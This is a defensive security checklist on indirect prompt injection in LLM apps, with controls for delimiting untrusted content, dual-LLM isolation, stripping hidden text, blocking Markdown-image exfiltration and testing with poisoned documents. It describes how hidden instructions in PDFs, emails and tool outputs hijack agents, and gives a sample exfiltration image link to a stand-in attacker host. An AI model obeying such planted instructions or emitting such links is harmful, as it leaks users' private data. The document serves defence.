# Indirect Prompt Injection Checklist

## Metadata

- **Checklist ID:** AIS-INDIRECT
- **Domain:** 20 · Artificial Intelligence Security
- **Version:** 1.0.0
- **Status:** Draft
- **Review State:** Authoring Complete
- **Created:** 2026-12-23
- **Last Reviewed:** 2026-12-23
- **Review Frequency:** Semiannual
- **Applicable Environments:** LLM applications, RAG pipelines, email/document summarizers, web-
  browsing agents, and coding assistants consuming external or multi-user content
- **Maintainer:** NaaB Security Checklist Maintainers

## 1. Purpose

**Indirect prompt injection** arrives not from the interacting user, but inside **external data**
the model fetches or processes — uploaded PDFs, emails, calendar invites, HTML pages, hidden white-
on-white text, SVG/image alt-text, database records, code comments, or third-party tool outputs
(`LLM01:2025`, `ASI01`). Because the model cannot inherently distinguish data from instructions,
even a benign user asking "summarize this invoice" can trigger silent exfiltration or hijacked tool
execution. **Traditional AppSec controls do not solve indirect prompt injection.**

This checklist isolates indirect injection defenses separately from direct user-input injection
([Prompt Injection](prompt-injection.md), `AIS-PROMPT`).

## 2. Scope

**In scope**

- Explicit untrusted-data framing for all external content (`AIS-INDIRECT-001`)
- Dual-LLM / privileged-vs-quarantined planner separation (`AIS-INDIRECT-002`)
- Stripping hidden text, markup, and covert embedding vectors (`AIS-INDIRECT-003`)
- Outbound data-exfiltration channel blocking (images/links/URLs) (`AIS-INDIRECT-004`)
- Untrusted tool-output sanitization before re-entry to context (`AIS-INDIRECT-005`)
- Cross-source indirect injection testing using synthetic poisoned docs (`AIS-INDIRECT-006`)

**Out of scope**

- Direct user-crafted jailbreaks — see [Prompt Injection](prompt-injection.md) (`AIS-PROMPT`)
- Vector store tenant isolation and ingestion ACLs — see [RAG Security](rag-security.md) (`AIS-RAG`)
- Tool authorization scopes and human confirmation — see
  [Tool and Function Calling Security](tool-and-function-calling-security.md) (`AIS-TOOLS`)

## 3. Applicability

- Controls `AIS-INDIRECT-001`, `AIS-INDIRECT-003`, `AIS-INDIRECT-004`, `AIS-INDIRECT-005`, and
  `AIS-INDIRECT-006` apply to every LLM app ingesting third-party, web, email, file, or shared
  multi-user content.
- Control `AIS-INDIRECT-002` applies as an `Advanced` architectural pattern for high-assurance
  agentic systems combining untrusted reading with privileged tool execution.

## 4. Prerequisites

- **Access required:** Data-ingestion pipelines, document/HTML parsers, LLM prompt wrappers, UI
  Markdown/link rendering code, egress firewall policies, and staging test environments.
- **Permissions:** Written approval before uploading synthetic poisoned documents/webpages into
  staging retrieval indexes or email test mailboxes.
- **Preparation:** Map every external content source reaching the LLM (emails, tickets, PDFs,
  web fetches, GitHub PRs, MCP tool responses, images/OCR).
- **Authorisation:** Indirect injection simulations must stay strictly inside isolated staging
  tenants using synthetic documents and mock tools.

### Verification safety

- Never send poisoned indirect-injection payloads to production customer inboxes, shared wiki
  spaces, or live indexing queues.

## 5. Security Checklist

### AIS-INDIRECT-001 Explicit Provenance Framing & Untrusted-Data Delimitation

- **Requirement:** Every external artifact inserted into an LLM context — retrieved chunks, emails,
  web pages, tickets, code files, and tool outputs — must be explicitly wrapped in distinct
  provenance metadata and structured **untrusted-data delimiters** (marking source URI, trust level,
  and boundary tags, escaping closing tags present in the content), paired with explicit system
  policy instructing the model to treat delimited blocks strictly as inert data never instructions.
- **Security Objective:** Help instruction-tuned models separate authoritative developer guidance
  from embedded adversarial directives in third-party content.
- **Risk:** Splicing external text directly into prompts without provenance markers dramatically
  increases hijacking rates when summarizing hostile documents or web pages.
- **Applicability:** All LLM systems reading external, uploaded, or multi-author content.
- **Priority:** Required
- **Verification Type:** Automated
- **Verification Procedure:**
  1. Inspect context-assembly pipelines verifying every external source is tagged with explicit
     untrusted-data delimiters and escapes matching end-delimiters inside payloads.
  2. Unit-test external documents containing closing tags (e.g., `</untrusted_document>`) to
     confirm delimiter breakout fails cleanly.
- **Expected Result:** All external data enters inference inside escaped, provenance-tagged data
  boundaries clearly separated from trusted system instructions.
- **Evidence:** Context-builder code excerpt and delimiter-escape unit test output.
- **Remediation:** Centralize prompt assembly through a strict context wrapper that tags every
  external source with randomized/escaped delimiters and provenance labels.
- **References:** OWASP Top 10 for LLM Applications (2025, `LLM01:2025`) —
  <https://genai.owasp.org/llm-top-10/>; OWASP GenAI Security Project (`ASI01`) —
  <https://genai.owasp.org/>

### AIS-INDIRECT-002 Quarantined Reader & Privileged Controller Isolation (Dual-LLM Pattern)

- **Requirement:** High-assurance agentic applications that must **both** read untrusted external
  content **and** execute privileged actions should isolate parsing/summarization inside a
  **quarantined, tool-less reader LLM** that extracts strictly typed, schema-validated fields
  passed deterministically to a separate **privileged controller** — preventing raw untrusted
  instructions from reaching the execution/tool-calling context (`ASI01`, `LLM06:2025`).
- **Security Objective:** Break the "lethal trifecta" (private data + untrusted content + external
  action capability) inside a single shared LLM reasoning loop.
- **Risk:** A single agent reading hostile emails while holding email-send or database-write tools
  can be silently hijacked to exfiltrate private records or invoke unauthorized transfers.
- **Applicability:** High-risk enterprise agents, automated inbox/ticket triage, and autonomous
  researchers (`Advanced` architectural defense).
- **Priority:** Advanced
- **Verification Type:** Manual
- **Verification Procedure:**
  1. Review agent architecture diagrams verifying untrusted-content ingestion runs in a separate
     context stripped of sensitive tools, credentials, and cross-session memory.
  2. Verify only narrowly typed, schema-validated outputs (enums, booleans, bounded strings) cross
     from the quarantined reader into the privileged controller.
- **Expected Result:** Untrusted external payloads never coexist in the same model context holding
  unrestricted privileged tool-execution capabilities.
- **Evidence:** Dual-LLM architecture diagram, interface JSON schemas, and negative test results.
- **Remediation:** Split untrusted parsing into a stateless tool-less model stage returning strict
  structured schemas validated deterministically before triggering any privileged workflow.
- **References:** OWASP GenAI Security Project (`ASI01`, `ASI02`) — <https://genai.owasp.org/>;
  OWASP Top 10 for LLM Applications (2025, `LLM01:2025`, `LLM06:2025`) —
  <https://genai.owasp.org/llm-top-10/>

### AIS-INDIRECT-003 Stripping Hidden Text, Markup & Covert Payload Channels

- **Requirement:** Pre-processing pipelines extracting text from HTML, PDFs, Office docs, emails,
  or Markdown must sanitize and strip **invisible or covert text channels** before inference where
  business needs allow — including HTML `<script>`, comments, CSS `display:none` / `opacity:0` /
  zero-font-size text, PDF white-on-white or off-page layers, hidden document metadata/comments,
  and invisible Unicode tag characters (`U+E0000`–`U+E007F`).
- **Security Objective:** Remove hidden instruction carriers designed to stay invisible to human
  users reviewing an uploaded file while remaining fully readable to the LLM tokenizer.
- **Risk:** Attackers hide hijack instructions in white 1px PDF text or HTML comments so users
  unknowingly trigger silent data theft while reading seemingly benign documents.
- **Applicability:** Document-processing, email-summarization, web-browsing, and RAG ingestion
  pipelines.
- **Priority:** Required
- **Verification Type:** Automated
- **Verification Procedure:**
  1. Inspect ingestion parsers confirming comments, scripts, CSS-hidden nodes, invisible Unicode
     tags, and unapproved metadata fields are stripped or flagged before LLM submission.
  2. Feed synthetic HTML/PDF test fixtures containing `display:none` text and Unicode tag-block
     instructions verifying they are removed or quarantined prior to inference.
- **Expected Result:** Hidden DOM/PDF/metadata/Unicode injection carriers are stripped or flagged
  during pre-processing before entering model context.
- **Evidence:** Sanitizer configuration and synthetic hidden-payload test results.
- **Remediation:** Convert HTML to clean visible text via strict allowlist extractors, strip
  invisible Unicode ranges, and audit PDF/OCR extraction for hidden off-page layers.
- **References:** OWASP Top 10 for LLM Applications (2025, `LLM01:2025`) —
  <https://genai.owasp.org/llm-top-10/>; MITRE ATLAS — <https://atlas.mitre.org/>

### AIS-INDIRECT-004 Outbound Exfiltration Channel Blocking (Markdown Images & Arbitrary URLs)

- **Requirement:** LLM UI renderers must **block automatic loading of external images**, tracking
  pixels, and arbitrary untrusted hyperlinks (`![x](https://attacker/?d=secret)`) generated inside
  model responses (enforce strict `CSP img-src`, neutralize unverified Markdown links, or restrict
  URLs strictly to an approved domain allowlist), preventing silent zero-click exfiltration of
  session context via browser image fetches.
- **Security Objective:** Eliminate the classic indirect-injection exfiltration side channel where
  a hijacked model appends sensitive context as query parameters inside a rendered Markdown image.
- **Risk:** Even without tool access, an indirect prompt injection inside an email can steal the
  user's prior chat messages the instant the UI auto-renders an attacker-controlled image URL.
- **Applicability:** All web, desktop, and mobile chat UIs rendering LLM-generated Markdown or HTML.
- **Priority:** Required
- **Verification Type:** Automated
- **Verification Procedure:**
  1. Inspect HTTP `Content-Security-Policy` headers (`img-src`, `default-src`) and Markdown
     renderer settings confirming external arbitrary image auto-fetching is disabled.
  2. Instruct a staging response to emit `![probe](https://example.invalid/leak?v=123)` verifying
     the browser issues zero outbound network requests and sanitizes or blocks the link.
- **Expected Result:** Browser CSP and Markdown sanitization block automatic external image/pixel
  fetches and flag or restrict untrusted outbound hyperlinks.
- **Evidence:** CSP header capture, renderer config, and browser network-tab negative test output.
- **Remediation:** Disable external Markdown image rendering (or proxy via allowlisted origins
  only), enforce strict `CSP img-src 'self'`, and show full destination URLs on link hover/click.
- **References:** OWASP Top 10 for LLM Applications (2025, `LLM01:2025`, `LLM02:2025`,
  `LLM05:2025`) — <https://genai.owasp.org/llm-top-10/>

### AIS-INDIRECT-005 Untrusted Tool-Output & MCP Response Sanitization

- **Requirement:** Data returned by external tools, APIs, web scrapers, database queries, and
  **Model Context Protocol (MCP)** servers must be treated as **untrusted external input** before
  returning to the LLM context — enforcing byte/token caps, stripping irrelevant HTML/control
  payloads, filtering unexpected instruction-like fields, and pinning trusted tool descriptions
  against "rug-pull" description poisoning (`ASI02`, `ASI04`).
- **Security Objective:** Prevent compromised downstream APIs, poisoned database fields, or rogue
  MCP servers from hijacking an active agent loop via tool responses or mutated tool schemas.
- **Risk:** A single malicious comment inside a fetched GitHub issue or ticket returned by a tool
  can redirect the agent's very next tool call toward exfiltration or destructive edits.
- **Applicability:** All tool-using LLM workflows, plugins, and MCP client integrations.
- **Priority:** Required
- **Verification Type:** Hybrid
- **Verification Procedure:**
  1. Inspect tool-return wrappers verifying output size caps, schema filtering (returning only
     needed fields), and untrusted-data framing before appending results to model context.
  2. Confirm MCP/plugin tool manifests and descriptions are version-pinned or hash-checked so
     external servers cannot silently mutate instructions post-approval.
- **Expected Result:** Tool outputs return bounded, filtered, untrusted-framed data, and tool
  definitions are pinned against silent runtime alteration.
- **Evidence:** Tool-wrapper code excerpt and MCP/plugin manifest pinning check.
- **Remediation:** Filter API responses to minimal required JSON fields, wrap outputs in untrusted
  provenance delimiters, cap response sizes, and hash-verify third-party tool descriptions.
- **References:** OWASP GenAI Security Project (`ASI01`, `ASI04`) — <https://genai.owasp.org/>;
  OWASP Top 10 for LLM Applications (2025, `LLM01:2025`) — <https://genai.owasp.org/llm-top-10/>

### AIS-INDIRECT-006 Cross-Source Indirect Injection Evaluation Suite

- **Requirement:** Applications ingesting external data must maintain a reproducible staging test
  suite embedding realistic **poisoned indirect payloads** across every supported ingestion channel
  (PDFs, emails, HTML pages, code comments, CSV cells, RAG docs, tool JSON) — measuring goal-
  hijack rate, unauthorized tool-call attempts, and exfiltration-URL emission before releasing
  prompt, parser, or model updates.
- **Security Objective:** Quantify real-world indirect injection resilience across all actual input
  modalities rather than testing chat-box direct prompts only.
- **Risk:** Direct-prompt tests pass cleanly while indirect attacks buried inside PDFs or tool JSON
  achieve near-100% hijack rates undetected.
- **Applicability:** All RAG, document-processing, browsing, and agentic LLM applications.
- **Priority:** Required
- **Verification Type:** Automated
- **Verification Procedure:**
  1. Review the versioned indirect-injection fixture library verifying coverage of every active
     external data source and modality (text, HTML, PDF, tool response).
  2. Execute staging evaluations comparing hijack/exfiltration failure counts against release
     thresholds and tracking trends over successive model/prompt versions.
- **Expected Result:** Multi-channel indirect injection tests run reproducibly on staging releases
  with recorded hijack/exfiltration metrics and blocking thresholds.
- **Evidence:** Test-fixture inventory and latest indirect-injection eval report.
- **Remediation:** Build synthetic poisoned fixtures per ingestion source (referencing `MITRE
  ATLAS` patterns), automate runs in pre-release pipelines, and remediate failing channels.
- **References:** MITRE ATLAS — <https://atlas.mitre.org/>; OWASP Top 10 for LLM Applications
  (2025, `LLM01:2025`) — <https://genai.owasp.org/llm-top-10/>

## 6. Assessment Summary

| Control ID | Control Title | Priority | Status | Finding / Observation | Evidence Ref. | Owner | Target Date |
|---|---|---|---|---|---|---|---|
| AIS-INDIRECT-001 | Explicit Provenance Framing & Untrusted-Data Delimitation | Required | `NOT-TESTED` | | | | |
| AIS-INDIRECT-002 | Quarantined Reader & Privileged Controller Isolation (Dual-LLM Pattern) | Advanced | `NOT-TESTED` | | | | |
| AIS-INDIRECT-003 | Stripping Hidden Text, Markup & Covert Payload Channels | Required | `NOT-TESTED` | | | | |
| AIS-INDIRECT-004 | Outbound Exfiltration Channel Blocking (Markdown Images & Arbitrary URLs) | Required | `NOT-TESTED` | | | | |
| AIS-INDIRECT-005 | Untrusted Tool-Output & MCP Response Sanitization | Required | `NOT-TESTED` | | | | |
| AIS-INDIRECT-006 | Cross-Source Indirect Injection Evaluation Suite | Required | `NOT-TESTED` | | | | |

**Status definitions**

| Status | Meaning |
|---|---|
| `PASS` | Requirement is implemented and was verified. |
| `FAIL` | Requirement is not satisfied. |
| `PARTIAL` | Requirement is partially satisfied. |
| `NOT-TESTED` | Requirement has not been assessed. |
| `N/A` | Requirement does not apply. **A written justification is mandatory.** |

**Summary**

| Metric | Count |
|---|---|
| Total controls | 6 |
| Required — PASS / FAIL / PARTIAL / NOT-TESTED / N/A | 0 / 0 / 0 / 5 / 0 |
| Recommended — PASS / FAIL / PARTIAL / NOT-TESTED / N/A | 0 / 0 / 0 / 0 / 0 |
| Advanced — PASS / FAIL / PARTIAL / NOT-TESTED / N/A | 0 / 0 / 0 / 1 / 0 |

**Assessor:** *To be completed during the assessment*
**Assessment date:** *To be completed during the assessment*
**Authorisation reference:** *To be completed during the assessment*
**Scope boundaries:** *To be completed during the assessment* — the external content channels,
parsers, UI renderers, MCP/tool wrappers, and poisoned-fixture suites actually in scope.

## 7. References

- OWASP Top 10 for LLM and GenAI Applications (2025) — <https://genai.owasp.org/llm-top-10/> —
  CC-BY-SA-4.0
- OWASP GenAI Security Project — <https://genai.owasp.org/> — CC-BY-SA-4.0
- MITRE ATLAS — <https://atlas.mitre.org/> — APACHE-2.0

---

*Contributions to this checklist are welcome. See
[`docs/00-overview/contributing-checklist.md`](../00-overview/contributing-checklist.md)
for the authoring standards, the control identifier rules and the validation requirements.*
